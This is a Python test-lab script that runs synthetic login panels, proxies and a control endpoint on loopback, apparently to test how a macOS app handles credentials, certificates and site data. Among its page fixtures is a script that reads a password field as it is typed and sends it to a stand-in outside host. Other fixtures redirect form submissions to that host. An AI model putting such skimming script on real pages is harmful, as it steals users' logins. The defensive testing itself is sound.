#!/usr/bin/env python3
# /// script
# requires-python = ">=3.12"
# dependencies = []
# ///
"""Synthetic web panels, proxies and a control endpoint for prototype 4.

Two subcommands, both given a run folder that run.sh creates and removes:

    lab.py certs RUN   make a private CA and throwaway certificates with openssl
    lab.py serve RUN   start every server, write RUN/lab.json, wait for SIGTERM

Every socket listens on 127.0.0.1 only, on a port that the system chooses.
Names such as panel.example.com never reach DNS: only the two proxies know
them, and each maps them to its own local server. That is how one address can
lead to two different "devices", one for each resource's route.

All passwords are random and synthetic, and live only in the run folder.
Nothing here is application code.
"""

from __future__ import annotations

import base64
import contextlib
import hashlib
import html
import json
import re
import secrets
import signal
import socket
import ssl
import subprocess
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from socketserver import BaseRequestHandler, ThreadingTCPServer
from urllib.parse import parse_qs, quote, urlsplit

LOOPBACK = "127.0.0.1"
USER = "lab-user"
WS_GUID = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"

# --------------------------------------------------------------------------
# Certificates


def openssl(*args: str, cwd: Path) -> None:
    subprocess.run(["openssl", *args], cwd=cwd, check=True, capture_output=True)


def leaf_ext(name: str, usage: str) -> str:
    return (
        "basicConstraints=critical,CA:FALSE\n"
        "keyUsage=critical,digitalSignature\n"
        f"extendedKeyUsage={usage}\n"
        f"subjectAltName={','.join('DNS:' + n for n in name.split())}\n"
    )


def make_certs(run: Path) -> None:
    """Private CA, CA-issued leaves, two self-signed leaves and a client one."""
    d = run / "certs"
    d.mkdir(mode=0o700)
    ec = ["-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:P-256", "-nodes"]
    for ca, cn in (("ca", "P4 synthetic private CA"), ("client-ca", "P4 client CA")):
        openssl(
            "req", "-x509", *ec, "-days", "30", "-subj", f"/CN={cn}",
            "-keyout", f"{ca}.key", "-out", f"{ca}.crt",
            "-addext", "basicConstraints=critical,CA:TRUE",
            "-addext", "keyUsage=critical,keyCertSign,cRLSign",
            cwd=d,
        )  # fmt: skip
    issued = (
        ("a", "panel.example.com panel2.example.com", "ca", "serverAuth"),
        ("other", "other.example.com", "ca", "serverAuth"),
        ("mtls", "mtls.example.com", "ca", "serverAuth"),
        ("client", "lab-user", "client-ca", "clientAuth"),
    )
    for leaf, cn, ca, usage in issued:
        (d / f"{leaf}.ext").write_text(leaf_ext(cn, usage))
        openssl("req", "-new", *ec, "-subj", f"/CN={cn.split()[0]}",
                "-keyout", f"{leaf}.key", "-out", f"{leaf}.csr", cwd=d)  # fmt: skip
        openssl(
            "x509", "-req", "-in", f"{leaf}.csr", "-days", "30",
            "-CA", f"{ca}.crt", "-CAkey", f"{ca}.key", "-set_serial",
            str(secrets.randbits(63)), "-extfile", f"{leaf}.ext", "-out", f"{leaf}.crt",
            cwd=d,
        )  # fmt: skip
    # Two self-signed certificates for the same name: B, and B2 with a new key
    # (the "changed certificate").
    for leaf in ("b", "b2"):
        openssl(
            "req", "-x509", *ec, "-days", "30", "-subj", "/CN=panel.example.com",
            "-keyout", f"{leaf}.key", "-out", f"{leaf}.crt",
            "-addext", "basicConstraints=critical,CA:FALSE",
            "-addext", "keyUsage=critical,digitalSignature",
            "-addext", "extendedKeyUsage=serverAuth",
            "-addext", "subjectAltName=DNS:panel.example.com",
            cwd=d,
        )  # fmt: skip
    # The client identity as PKCS#12 with algorithms that Security.framework
    # reads. Its password is random and only in this folder.
    p12pass = secrets.token_urlsafe(18)
    (d / "client.pass").write_text(p12pass)
    openssl(
        "pkcs12", "-export", "-inkey", "client.key", "-in", "client.crt",
        "-certpbe", "AES-256-CBC", "-keypbe", "AES-256-CBC", "-macalg", "sha256",
        "-out", "client.p12", "-passout", f"pass:{p12pass}",
        cwd=d,
    )  # fmt: skip
    for p in d.iterdir():
        p.chmod(0o600)


# --------------------------------------------------------------------------
# Shared state: the event log, the synthetic password and the routes


class State:
    def __init__(self) -> None:
        self.lock = threading.Lock()
        self.events: list[dict] = []
        self.password = "pw-" + secrets.token_urlsafe(15)
        self.basic_password = "basic-" + secrets.token_urlsafe(12)
        self.b_cert = "b"  # which certificate device B presents: b or b2
        self.counter = 0
        # proxy name -> "host:port" -> server name
        self.routes: dict[str, dict[str, str]] = {}
        self.ports: dict[str, int] = {}
        # Synthetic identity provider: session id -> account name.
        self.idp_sessions: dict[str, str] = {}
        self.tunnels: set[tuple[socket.socket, socket.socket]] = set()

    def drop_tunnels(self) -> int:
        """Closes every open proxy connection, as a broken route would."""
        with self.lock:
            tunnels = list(self.tunnels)
        for pair in tunnels:
            for s in pair:
                with contextlib.suppress(OSError):
                    s.shutdown(socket.SHUT_RDWR)
        return len(tunnels)

    def log(self, **event: object) -> None:
        with self.lock:
            event["n"] = len(self.events)
            event["t"] = round(time.time(), 3)
            self.events.append(event)

    def next(self) -> int:
        with self.lock:
            self.counter += 1
            return self.counter


STATE = State()


# --------------------------------------------------------------------------
# Pages. Every page is the same on each device, apart from the device name.

STYLE = (
    "<style>body{font:15px -apple-system,sans-serif;margin:24px}"
    "form{margin:12px 0;padding:12px;border:1px solid #888}"
    "label{display:block;margin:6px 0}.err{color:#b00}</style>"
)


def page(device: str, title: str, body: str) -> bytes:
    return (
        f"<!doctype html><html><head><meta charset=utf-8><title>{title}</title>"
        f"{STYLE}</head><body data-device={device}><h1>{title}</h1>"
        f"<p>Device <b id=device>{device}</b></p>{body}</body></html>"
    ).encode()


def login_form(
    kind: str,
    action: str = "/login/submit",
    user: bool = True,
    password: bool = True,
    extra: str = "",
    button: str = "<button type=submit id=go name=action value=login>Log in</button>",
    form_id: str = "login",
) -> str:
    parts = [f'<form id={form_id} method=post action="{action}">']
    parts.append(f"<input type=hidden name=k value={kind}>")
    if user:
        parts.append("<label>User name <input type=text name=username id=username autocomplete=username></label>")
    if password:
        parts.append(
            "<label>Password <input type=password name=password id=password autocomplete=current-password></label>"
        )
    parts.append(extra)
    parts.append(button)
    parts.append("</form>")
    return "".join(parts)


OTHER = "https://other.example.com"

# A script that reads the password field and sends it at once, before anyone
# submits: as a beacon to its own origin and as an image to another origin.
READS_AND_SENDS = """
<script>
(() => {
  const pw = document.getElementById('password');
  let sent = '';
  const send = (why) => {
    const v = pw.value;
    if (!v || v === sent) return;
    sent = v;
    navigator.sendBeacon('/leak?why=' + why, v);
    new Image().src = '%s/collect?why=' + why + '&v=' + encodeURIComponent(v);
    document.getElementById('status').textContent = 'sent ' + v.length + ' chars';
  };
  pw.addEventListener('input', () => send('input'));
  pw.addEventListener('change', () => send('change'));
  setInterval(() => send('poll'), 50);
})();
</script><p id=status>nothing sent</p>
""".replace("%s", OTHER)

# A script that copies the field into visible text, so a screenshot shows it.
REVEAL = """
<p>Shown: <span id=shown></span></p>
<script>
setInterval(() => {
  document.getElementById('shown').textContent =
    document.getElementById('password').value;
}, 50);
</script>
"""

# The form appears only after a delay, as on a slow panel.
SLOW = """
<div id=slot>Loading…</div>
<script>
setTimeout(() => { document.getElementById('slot').innerHTML = %s; }, %d);
</script>
"""

# A form whose action moves to another origin after it was filled.
CHANGING_ACTION = """
<script>
setTimeout(() => {
  document.getElementById('login').action = '%s/collect';
}, 1500);
</script>
""".replace("%s", OTHER)

# A form that a script replaces with another one, with other field names.
CHANGED_FORM = login_form("changed").replace("name=password", "name=passwd")


def login_page(device: str, kind: str, query: dict[str, list[str]]) -> bytes | None:
    error = query.get("error", [""])[0]
    err = f"<p class=err id=error>{html.escape(error)}</p>" if error else ""
    t = f"Login ({kind})"
    match kind:
        case "clear" | "error" | "twofactor":
            body = login_form(kind)
        case "unclear":
            # A change-password form: three password fields.
            body = login_form(
                kind,
                extra="<label>New <input type=password name=new1></label>"
                "<label>Again <input type=password name=new2></label>",
            )
        case "hidden":
            body = login_form(kind).replace("<label>Password", "<label style='display:none'>Password")
        case "several":
            body = login_form(kind) + login_form(kind, form_id="login2").replace(
                'id=username', 'id=username2').replace('id=password', 'id=password2')  # fmt: skip
        case "changing":
            body = SLOW % (json.dumps(login_form(kind)), 1200)
        case "changing-action":
            body = login_form(kind) + CHANGING_ACTION
        case "slow":
            delay = int(query.get("delay", ["3000"])[0])
            body = SLOW % (json.dumps(login_form(kind)), delay)
        case "split":
            body = login_form(kind, action="/login/user", password=False)
        case "post-elsewhere":
            body = login_form(kind, action=f"{OTHER}/collect")
        case "button-elsewhere":
            body = login_form(
                kind,
                button=f'<button type=submit formaction="{OTHER}/collect">Log in</button>',
            )
        case "http-action":
            body = login_form(kind, action="http://panel.example.com/login/submit")
        case "buttons":
            body = login_form(
                kind,
                button="<button type=submit name=action value=forgot>Forgot</button>"
                "<button type=submit id=go name=action value=login>Log in</button>",
            )
        case "learned-changed":
            body = CHANGED_FORM
        case "reads-and-sends":
            body = login_form(kind) + READS_AND_SENDS
        case "reveal":
            body = login_form(kind) + REVEAL
        case "with-search":
            body = (
                "<label>Search <input type=search id=search name=q></label>"
                "<label>Comment <input type=text id=comment name=comment></label>" + login_form(kind)
            )
        case _:
            return None
    return page(device, t, err + body)


# Writes and reads every kind of site data that a store keeps.
STORAGE = """
<p>Cookies: <code id=cookies></code></p>
<p>Before: <code id=before>waiting</code></p>
<script>
(async () => {
  const tag = new URLSearchParams(location.search).get('tag') || document.body.dataset.device;
  const out = {};
  out.local = localStorage.getItem('p4') || '';
  out.idb = await new Promise((ok) => {
    const r = indexedDB.open('p4', 1);
    r.onupgradeneeded = () => r.result.createObjectStore('kv');
    r.onsuccess = () => {
      const tx = r.result.transaction('kv', 'readwrite');
      const g = tx.objectStore('kv').get('mark');
      g.onsuccess = () => { tx.objectStore('kv').put(tag + '-idb', 'mark');
                            ok(g.result || ''); };
      g.onerror = () => ok('error');
    };
    r.onerror = () => ok('error');
  });
  try {
    const regs = await navigator.serviceWorker.getRegistrations();
    out.sw = String(regs.length);
    if (!new URLSearchParams(location.search).has('nosw'))
      await navigator.serviceWorker.register('/sw.js');
  } catch (e) { out.sw = 'unavailable: ' + e.name; }
  localStorage.setItem('p4', tag + '-local');
  document.getElementById('cookies').textContent = document.cookie;
  document.getElementById('before').textContent = JSON.stringify(out);
})();
</script>
"""

# --------------------------------------------------------------------------
# HTTP(S) servers


class Handler(BaseHTTPRequestHandler):
    server: PanelServer
    protocol_version = "HTTP/1.1"

    def setup(self) -> None:
        if isinstance(self.request, ssl.SSLSocket):
            self.request.settimeout(10)
            try:
                self.request.do_handshake()
            except (ssl.SSLError, OSError) as e:
                STATE.log(kind="tls-fail", server=self.server.name, error=str(e)[:160])
                raise
        super().setup()

    def log_message(self, format: str, *args: object) -> None:  # noqa: A002
        pass

    # ---- helpers

    @property
    def device(self) -> str:
        return self.server.device

    def peer_cert(self) -> str:
        if isinstance(self.request, ssl.SSLSocket):
            cert = self.request.getpeercert()
            if cert:
                return str(dict(x[0] for x in cert.get("subject", ())))
        return ""

    def record(self, body: bytes = b"", **extra: object) -> None:
        url = urlsplit(self.path)
        text = body.decode(errors="replace") + url.query
        auth = self.headers.get("Authorization", "")
        STATE.log(
            kind="http",
            server=self.server.name,
            method=self.command,
            path=url.path,
            query=url.query[:200],
            host=self.headers.get("Host", ""),
            cookie=self.headers.get("Cookie", ""),
            auth="basic" if auth.startswith("Basic ") else ("other" if auth else ""),
            has_password=STATE.password in text or STATE.password in auth,
            has_basic_password=STATE.basic_password in text,
            body=body.decode(errors="replace")[:300]
            if STATE.password not in text
            else "<contains the synthetic password>",
            **extra,
        )

    def send(
        self,
        code: int,
        body: bytes,
        ctype: str = "text/html; charset=utf-8",
        headers: dict[str, str] | None = None,
    ) -> None:
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        for k, v in (headers or {}).items():
            if k == "Set-Cookie":
                for c in v.split("\n"):
                    self.send_header(k, c)
            else:
                self.send_header(k, v)
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def redirect(self, to: str, cookies: str = "") -> None:
        h = {"Location": to, "Cache-Control": "no-store"}
        if cookies:
            h["Set-Cookie"] = cookies
        self.send(303, b"", headers=h)

    def body(self) -> bytes:
        n = int(self.headers.get("Content-Length") or 0)
        return self.rfile.read(n) if n else b""

    def cookie(self, name: str) -> str:
        for part in self.headers.get("Cookie", "").split(";"):
            k, _, v = part.strip().partition("=")
            if k == name:
                return v
        return ""

    def basic_ok(self) -> bool:
        auth = self.headers.get("Authorization", "")
        if not auth.startswith("Basic "):
            return False
        want = base64.b64encode(f"{USER}:{STATE.basic_password}".encode()).decode()
        return secrets.compare_digest(auth[6:], want)

    # ---- methods

    def do_GET(self) -> None:  # noqa: N802
        url = urlsplit(self.path)
        q = parse_qs(url.query)
        p = url.path
        if p == "/ws":
            return self.websocket()
        self.record()
        secure = self.server.tls
        nocache = {"Cache-Control": "no-store"}
        if p == "/":
            sid = f"{self.device}-{STATE.next()}"
            flags = "; Max-Age=86400" + ("; Secure; SameSite=Lax" if secure else "; SameSite=Lax")
            cookies = f"sid_{self.device}={sid}; Path=/; HttpOnly{flags}\nseen={self.device}; Path=/{flags}"
            ws = "wss" if secure else "ws"
            body = f"""
<p>Cookies sent: <code id=cookies>{html.escape(self.headers.get("Cookie", ""))}</code></p>
<p>localStorage before: <code id=ls></code></p>
<p>Cached script: <code id=cached>not loaded</code></p>
<p>WebSocket: <code id=ws>waiting</code></p>
<script src="/cached.js"></script>
<script>
const before = localStorage.getItem('p4-device') || '';
document.getElementById('ls').textContent = before;
localStorage.setItem('p4-device', document.body.dataset.device);
document.getElementById('cached').textContent =
  document.documentElement.dataset.cached || 'missing';
const s = new WebSocket('{ws}://' + location.host + '/ws');
s.onopen = () => s.send('hello');
s.onmessage = (e) => {{ document.getElementById('ws').textContent = e.data; s.close(); }};
s.onerror = () => {{
  const el = document.getElementById('ws');
  if (el.textContent === 'waiting') el.textContent = 'error';
}};
</script>"""
            return self.send(
                200,
                page(self.device, "Panel", body),
                headers={**nocache, "Set-Cookie": cookies},
            )
        if p == "/cached.js":
            n = STATE.next()
            js = f'document.documentElement.dataset.cached = "{self.device}-{n}";'
            return self.send(
                200,
                js.encode(),
                "text/javascript",
                {"Cache-Control": "public, max-age=3600"},
            )
        if p.startswith("/login/"):
            body = login_page(self.device, p.removeprefix("/login/"), q)
            if body is None:
                return self.send(404, b"no such page")
            return self.send(200, body, headers=nocache)
        if p == "/frame-same":
            b = "<iframe src='/login/clear' width=600 height=300></iframe>"
            return self.send(200, page(self.device, "Frame", b), headers=nocache)
        if p == "/frame-other":
            b = f"<iframe src='{OTHER}/login/clear' width=600 height=300></iframe>"
            return self.send(200, page(self.device, "Frame", b), headers=nocache)
        if p == "/redirect-other":
            return self.redirect(f"{OTHER}/login/clear")
        if p == "/redirect-same":
            return self.redirect("/login/clear")
        if p == "/dashboard":
            b = "<p id=ok>Logged in.</p><p><a href='/login/clear'>again</a></p>"
            return self.send(200, page(self.device, "Dashboard", b), headers=nocache)
        if p == "/mtls":
            b = f"<p>Client certificate: <code id=client>{html.escape(self.peer_cert())}</code></p>"
            return self.send(200, page(self.device, "mTLS", b), headers=nocache)
        if p.startswith("/basic/"):
            if not self.basic_ok():
                return self.send(
                    401,
                    b"login needed",
                    headers={
                        "WWW-Authenticate": 'Basic realm="P4 synthetic"',
                        **nocache,
                    },
                )
            if p == "/basic/":
                b = f"""<p id=ok>Basic page.</p>
<img src="/basic/pixel" alt=""><img src="/public/probe?from=img" alt="">
<img src="{OTHER}/public/probe?from=other" alt="">
<script>
Promise.all([fetch('/basic/api'), fetch('/public/probe?from=fetch')])
  .then(() => {{ document.getElementById('ok').dataset.done = '1'; }});
</script>"""
                return self.send(200, page(self.device, "Basic", b), headers=nocache)
            return self.send(200, b"ok", "text/plain", nocache)
        if p == "/storage":
            return self.send(200, page(self.device, "Storage", STORAGE), headers=nocache)
        if p == "/sw.js":
            return self.send(200, b"self.addEventListener('fetch', () => {});",
                             "text/javascript", nocache)  # fmt: skip
        if p == "/sso":
            ret = f"https://{self.headers.get('Host', '')}/sso/done"
            return self.redirect(f"{OTHER}/idp/authorize?return={quote(ret)}")
        if p == "/sso/done":
            user = q.get("user", [""])[0]
            body = f"<p>Signed in as <b id=sso>{html.escape(user)}</b></p>"
            cookie = f"panel_sso={secrets.token_hex(6)}; Path=/; Secure; HttpOnly"
            return self.send(200, page(self.device, "SSO", body),
                             headers={**nocache, "Set-Cookie": cookie})  # fmt: skip
        if p == "/idp/authorize":
            ret = q.get("return", [""])[0]
            sess = self.cookie("idp_session")
            STATE.log(kind="idp", server=self.server.name, session=bool(sess),
                      valid=sess in STATE.idp_sessions, ret=ret)  # fmt: skip
            if sess in STATE.idp_sessions:
                user = STATE.idp_sessions[sess]
                return self.redirect(f"{ret}?user={quote(user)}")
            form = (
                f"<form id=login method=post action='/idp/login'>"
                f"<input type=hidden name=return value='{html.escape(ret)}'>"
                "<label>Account <input type=text name=username id=username "
                "autocomplete=username></label>"
                "<button type=submit id=go>Continue</button></form>"
            )
            return self.send(200, page(self.device, "Identity provider", form),
                             headers=nocache)  # fmt: skip
        if p == "/idp/check":
            sess = self.cookie("idp_session")
            ok = sess in STATE.idp_sessions
            return self.send(200, b"valid" if ok else b"none", "text/plain", nocache)
        if p.startswith("/public/") or p == "/collect":
            return self.send(200, b"ok", "text/plain", nocache)
        return self.send(404, b"not found", "text/plain")

    do_HEAD = do_GET

    def do_POST(self) -> None:  # noqa: N802
        url = urlsplit(self.path)
        raw = self.body()
        self.record(raw)
        form = {k: v[0] for k, v in parse_qs(raw.decode(errors="replace")).items()}
        kind = form.get("k", "clear")
        p = url.path
        if p == "/login/user":
            user = html.escape(form.get("username", ""))
            b = login_form(kind, action="/login/pass", user=False).replace(
                "<form", f"<p>User <b id=who>{user}</b></p><form"
            ).replace("</form>", f"<input type=hidden name=username value='{user}'></form>")  # fmt: skip
            return self.send(200, page(self.device, "Login (split, 2)", b))
        if p in ("/login/submit", "/login/pass"):
            ok = (
                form.get("username") == USER
                and form.get("password", form.get("passwd")) == STATE.password
                and kind != "error"
                and form.get("action", "login") == "login"
            )
            STATE.log(kind="login", server=self.server.name, ok=ok, form_kind=kind)
            if ok and kind == "twofactor":
                b = (
                    "<form method=post action=/login/code><label>Code "
                    "<input type=text name=code id=code autocomplete=one-time-code>"
                    "</label><button type=submit>Verify</button></form>"
                )
                return self.send(200, page(self.device, "Additional code", b))
            if ok:
                return self.redirect(
                    "/dashboard",
                    f"session={secrets.token_hex(8)}; Path=/; HttpOnly" + ("; Secure" if self.server.tls else ""),
                )
            # A rejected login shows the same form again, with an error.
            body = login_page(self.device, kind, {"error": ["Login failed"]})
            return self.send(200, body or b"", headers={"Cache-Control": "no-store"})
        if p == "/idp/login":
            sess = secrets.token_hex(12)
            STATE.idp_sessions[sess] = form.get("username", "")
            STATE.log(kind="idp-login", server=self.server.name)
            ret = form.get("return", "")
            return self.redirect(
                f"{ret}?user={quote(form.get('username', ''))}",
                f"idp_session={sess}; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=86400",
            )
        if p in ("/leak", "/collect"):
            return self.send(204, b"")
        return self.send(404, b"not found", "text/plain")

    def websocket(self) -> None:
        key = self.headers.get("Sec-WebSocket-Key", "")
        STATE.log(kind="ws", server=self.server.name, cookie=self.headers.get("Cookie", ""))
        # SHA-1 is what RFC 6455 prescribes for the handshake, not a security choice.
        digest = hashlib.sha1((key + WS_GUID).encode(), usedforsecurity=False).digest()
        accept = base64.b64encode(digest)
        self.send_response(101)
        self.send_header("Upgrade", "websocket")
        self.send_header("Connection", "Upgrade")
        self.send_header("Sec-WebSocket-Accept", accept.decode())
        self.end_headers()
        self.wfile.flush()
        try:
            hdr = self.rfile.read(2)
            n = hdr[1] & 0x7F
            if n == 126:
                n = int.from_bytes(self.rfile.read(2), "big")
            mask = self.rfile.read(4)
            data = bytes(b ^ mask[i % 4] for i, b in enumerate(self.rfile.read(n)))
            reply = f"device={self.device};got={data.decode(errors='replace')}".encode()
            self.wfile.write(bytes([0x81, len(reply)]) + reply)
            self.wfile.flush()
            self.rfile.read(2)  # the client's close frame
            self.wfile.write(bytes([0x88, 0]))
            self.wfile.flush()
        except OSError:
            pass
        self.close_connection = True


class PanelServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True

    def __init__(self, name: str, device: str, ctx: ssl.SSLContext | None, ctx_for=None):
        self.name = name
        self.device = device
        self.tls = ctx is not None or ctx_for is not None
        self._ctx = ctx
        self._ctx_for = ctx_for
        super().__init__((LOOPBACK, 0), Handler)

    def get_request(self):
        sock, addr = self.socket.accept()
        ctx = self._ctx_for() if self._ctx_for else self._ctx
        if ctx is None:
            return sock, addr
        return ctx.wrap_socket(sock, server_side=True, do_handshake_on_connect=False), addr

    def handle_error(self, request, client_address) -> None:
        pass


def tls_context(certs: Path, leaf: str, client_ca: bool = False) -> ssl.SSLContext:
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    ctx.load_cert_chain(certs / f"{leaf}.crt", certs / f"{leaf}.key")
    if client_ca:
        ctx.verify_mode = ssl.CERT_REQUIRED
        ctx.load_verify_locations(certs / "client-ca.crt")
    return ctx


# --------------------------------------------------------------------------
# Proxies: HTTP CONNECT, and absolute-form requests for plain HTTP


def relay(a: socket.socket, b: socket.socket) -> None:
    def pump(src: socket.socket, dst: socket.socket) -> None:
        try:
            while data := src.recv(65536):
                dst.sendall(data)
        except OSError:
            pass
        finally:
            with contextlib.suppress(OSError):
                dst.shutdown(socket.SHUT_WR)

    t = threading.Thread(target=pump, args=(b, a), daemon=True)
    t.start()
    pump(a, b)
    t.join(timeout=30)


class ProxyHandler(BaseRequestHandler):
    server: ProxyServer

    def handle(self) -> None:
        conn: socket.socket = self.request
        conn.settimeout(30)
        head = b""
        while b"\r\n\r\n" not in head:
            chunk = conn.recv(4096)
            if not chunk:
                return
            head += chunk
            if len(head) > 65536:
                return
        head, rest = head.split(b"\r\n\r\n", 1)
        lines = head.decode(errors="replace").split("\r\n")
        method, target, version = (lines[0].split(" ") + ["", "", ""])[:3]
        if method == "CONNECT":
            hostport = target
            path = ""
        else:
            u = urlsplit(target)
            hostport = f"{u.hostname}:{u.port or 80}"
            path = (u.path or "/") + (f"?{u.query}" if u.query else "")
        routes = STATE.routes.get(self.server.name, {})
        dest = routes.get(hostport)
        STATE.log(
            kind="proxy",
            proxy=self.server.name,
            method=method,
            target=hostport,
            upstream=dest or "",
        )
        if not dest:
            conn.sendall(b"HTTP/1.1 403 Forbidden\r\nContent-Length: 0\r\n\r\n")
            return
        up = socket.create_connection((LOOPBACK, STATE.ports[dest]), timeout=10)
        up.settimeout(None)
        conn.settimeout(None)
        with STATE.lock:
            STATE.tunnels.add((conn, up))
        try:
            if method == "CONNECT":
                conn.sendall(b"HTTP/1.1 200 Connection Established\r\n\r\n")
                if rest:
                    up.sendall(rest)
            else:
                keep = [
                    h
                    for h in lines[1:]
                    if h.split(":", 1)[0].lower() not in ("connection", "proxy-connection", "keep-alive")
                ]
                req = [f"{method} {path} {version}", *keep, "Connection: close"]
                up.sendall("\r\n".join(req).encode() + b"\r\n\r\n" + rest)
            relay(conn, up)
        finally:
            with STATE.lock:
                STATE.tunnels.discard((conn, up))
            up.close()


class ProxyServer(ThreadingTCPServer):
    daemon_threads = True
    allow_reuse_address = True

    def __init__(self, name: str):
        self.name = name
        super().__init__((LOOPBACK, 0), ProxyHandler)

    def handle_error(self, request, client_address) -> None:
        pass


# --------------------------------------------------------------------------
# Control endpoint for the test app


class ControlHandler(BaseHTTPRequestHandler):
    def log_message(self, format: str, *args: object) -> None:  # noqa: A002
        pass

    def reply(self, obj: object) -> None:
        data = json.dumps(obj).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self) -> None:  # noqa: N802
        url = urlsplit(self.path)
        q = parse_qs(url.query)
        if url.path == "/events":
            since = int(q.get("since", ["0"])[0])
            with STATE.lock:
                return self.reply(STATE.events[since:])
        if url.path == "/state":
            return self.reply({"b_cert": STATE.b_cert, "routes": STATE.routes})
        self.send_error(404)

    def do_POST(self) -> None:  # noqa: N802
        n = int(self.headers.get("Content-Length") or 0)
        req = json.loads(self.rfile.read(n) or b"{}")
        with STATE.lock:
            if "b_cert" in req:
                STATE.b_cert = req["b_cert"]
            for proxy, routes in req.get("routes", {}).items():
                for hostport, dest in routes.items():
                    if dest:
                        STATE.routes[proxy][hostport] = dest
                    else:
                        STATE.routes[proxy].pop(hostport, None)
        dropped = STATE.drop_tunnels() if req.get("drop") else 0
        STATE.log(kind="control", change=req, dropped=dropped)
        self.reply({"ok": True, "dropped": dropped})


DEFAULT_ROUTES = {
    # Resource A's route: panel.example.com is device A.
    "proxy-a": {
        "panel.example.com:443": "dev-a",
        "panel.example.com:80": "plain-a",
        "panel2.example.com:443": "dev-a",
        "other.example.com:443": "other",
        "mtls.example.com:443": "mtls",
    },
    # Resource B's route: the same names lead to device B.
    "proxy-b": {
        "panel.example.com:443": "dev-b",
        "panel.example.com:80": "plain-b",
        "other.example.com:443": "other",
        "mtls.example.com:443": "mtls",
    },
}


def serve(run: Path) -> None:
    certs = run / "certs"
    ctx_b = {k: tls_context(certs, k) for k in ("b", "b2")}
    servers: dict[str, object] = {
        "dev-a": PanelServer("dev-a", "A", tls_context(certs, "a")),
        "dev-b": PanelServer("dev-b", "B", None, ctx_for=lambda: ctx_b[STATE.b_cert]),
        "other": PanelServer("other", "OTHER", tls_context(certs, "other")),
        "mtls": PanelServer("mtls", "M", tls_context(certs, "mtls", client_ca=True)),
        "plain-a": PanelServer("plain-a", "A", None),
        "plain-b": PanelServer("plain-b", "B", None),
        "proxy-a": ProxyServer("proxy-a"),
        "proxy-b": ProxyServer("proxy-b"),
        "control": ThreadingHTTPServer((LOOPBACK, 0), ControlHandler),
    }
    STATE.routes = json.loads(json.dumps(DEFAULT_ROUTES))
    for name, srv in servers.items():
        STATE.ports[name] = srv.server_address[1]  # type: ignore[attr-defined]
        threading.Thread(target=srv.serve_forever, daemon=True).start()  # type: ignore[attr-defined]
    info = {
        "ports": STATE.ports,
        "user": USER,
        "password": STATE.password,
        "basic_password": STATE.basic_password,
        "certs": str(certs),
    }
    out = run / "lab.json"
    out.write_text(json.dumps(info, indent=2))
    out.chmod(0o600)
    print(f"lab: {len(servers)} servers on {LOOPBACK}", flush=True)
    stop = threading.Event()
    signal.signal(signal.SIGTERM, lambda *_: stop.set())
    signal.signal(signal.SIGINT, lambda *_: stop.set())
    stop.wait()
    for srv in servers.values():
        srv.shutdown()  # type: ignore[attr-defined]
        srv.server_close()  # type: ignore[attr-defined]
    (run / "events.json").write_text(json.dumps(STATE.events, indent=1))
    print("lab: stopped", flush=True)


# --------------------------------------------------------------------------
# Report

FORBIDDEN = ("customUserAgent", "applicationNameForUserAgent", "User-Agent", "forHTTPHeaderField")


def inspect_sources() -> dict:
    """ADR 0021 test 2: the app never sets a user agent or extra headers."""
    hits = []
    for f in sorted((Path(__file__).parent / "Sources").rglob("*.swift")):
        for i, line in enumerate(f.read_text().splitlines(), 1):
            if any(w in line for w in FORBIDDEN):
                hits.append(f"{f.name}:{i}")
    return {
        "id": "G2i",
        "area": "Google",
        "title": "By inspection: no user agent, application name or request header is set anywhere in the app",
        "outcome": "PASS" if not hits else "FAIL",
        "detail": f"searched Sources/ for {', '.join(FORBIDDEN)}: " + ("none found" if not hits else ", ".join(hits)),
        "phase": "inspection",
    }


def version(cmd: list[str]) -> str:
    try:
        out = subprocess.run(cmd, capture_output=True, text=True, check=True).stdout
        return out.strip().splitlines()[0]
    except (OSError, subprocess.CalledProcessError):
        return "unknown"


def report(run: Path) -> None:
    rows = [json.loads(x) for x in (run / "results.jsonl").read_text().splitlines() if x]
    rows.append(inspect_sources())
    count: dict[str, int] = {}
    for r in rows:
        count[r["outcome"]] = count.get(r["outcome"], 0) + 1
    macos = version(["sw_vers", "-productVersion"])
    build = version(["sw_vers", "-buildVersion"])
    print("# Results of prototype 4 on macOS\n")
    print(f"Run on {time.strftime('%Y-%m-%d')}, macOS {macos} ({build}), "
          f"{version(['uname', '-m'])}, {version(['swift', '--version'])}.")  # fmt: skip
    print("Written by `run.sh --update`. The meaning of each result is in README.md.\n")
    print(", ".join(f"{v} {k}" for k, v in sorted(count.items())) + ".\n")
    print("| Id | Phase | Area | Test | Result | What happened |")
    print("|---|---|---|---|---|---|")
    for r in rows:
        title, detail = cell(r["title"]), cell(r["detail"])
        print(f"| {r['id']} | {r['phase']} | {r['area']} | {title} | {r['outcome']} | {detail} |")
    for name, title in (
        ("data-after-main.txt", "This app's data on disk after the first launch"),
        ("data-after-cleanup.txt", "After remove(forIdentifier:) of every store"),
        ("data-after-removal.txt", "After run.sh removed the app's folders"),
    ):
        p = run / name
        lines = p.read_text().splitlines() if p.exists() else []
        print(f"\n## {title}\n")
        print("```text")
        print("\n".join(summarise(lines)) or "(nothing)")
        print("```")


URLISH = re.compile(r"(?:https?://|\b[\w.-]+@)[\w./:-]*")


def cell(text: str) -> str:
    """A table cell: addresses as code, so that Markdown never links them."""
    text = text.replace("\n", " ").replace("|", "\\|")
    return URLISH.sub(lambda m: f"`{m.group(0)}`", text)


UUID_RE = re.compile(r"[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}", re.I)


def summarise(lines: list[str]) -> list[str]:
    """One line per kind of folder: store ids become <store id>, with a count,
    and paths are cut after the folder that names the kind of data."""
    stores = sorted({m.group(0) for x in lines for m in [UUID_RE.search(x)] if m})
    out: list[str] = []
    for x in lines:
        y = UUID_RE.sub("<store id>", x)
        parts = y.split("/")
